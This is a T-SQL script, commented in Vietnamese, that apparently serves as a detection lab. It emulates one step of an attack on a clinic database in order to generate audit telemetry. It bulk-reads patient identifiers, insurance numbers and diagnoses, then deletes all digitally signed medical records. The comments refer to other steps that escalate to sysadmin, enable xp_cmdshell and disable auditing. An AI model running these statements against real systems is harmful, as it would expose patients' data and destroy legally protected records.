-- abuse_svc_his_read_delete_emr.sql - Kich ban 3, P4 (doc hang loat + xoa benh an); P2 da lam o guide §7.3.
-- Lab co lap. MITRE: T1078/T1098, T1005, T1485.
-- Thu tu chay: enable_xp_cmdshell (P3) -> file nay (P4; P2 da lam o guide §7.3) -> disable_sql_audit (P5)
-- Phai doc/xoa khi audit con ON moi sinh 33205 lam ground truth.  tat audit truoc thi DELETE khong con dau vet de bat.
-- Tien de: phien da o quyen sysadmin (lay o P2 qua single-user mode, xem README.md).
-- Telemetry sinh ra (audit con ON): 33205 SELECT sl lon, 33205 DELETE ho so da ky (vuot DENY).

SELECT SYSUTCDATETIME() AS P4_BatDau;   -- P4 (doc dump + xoa); P2 da lam o guide §7.3
GO

-- P2 (persistence) da chay o guide §7.3 qua single-user mode (ALTER SERVER ROLE sysadmin, sinh 33205 role-change 1 lan).
-- Khong lap lai o day de tranh dem 2 lan 33205 role-change. File nay chay khi phien da la sysadmin.

-- P4a: doc hang loat (T1005) -> dump toan bo bang, sinh 33205 SELECT lon, khac han SELECT le cua nhieu nen.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri
FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO

-- P4b: xoa benh an da ky so (T1485). Dieu 7 khoan 10 Luat 15/2023/QH15 cam tay xoa, sua chua lam sai lech ho so benh an. Sinh 33205 DELETE tren DaKySoTT13 = 1.
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn
WHERE DaKySoTT13 = 1;
GO

SELECT SYSUTCDATETIME() AS P4_KetThuc;
GO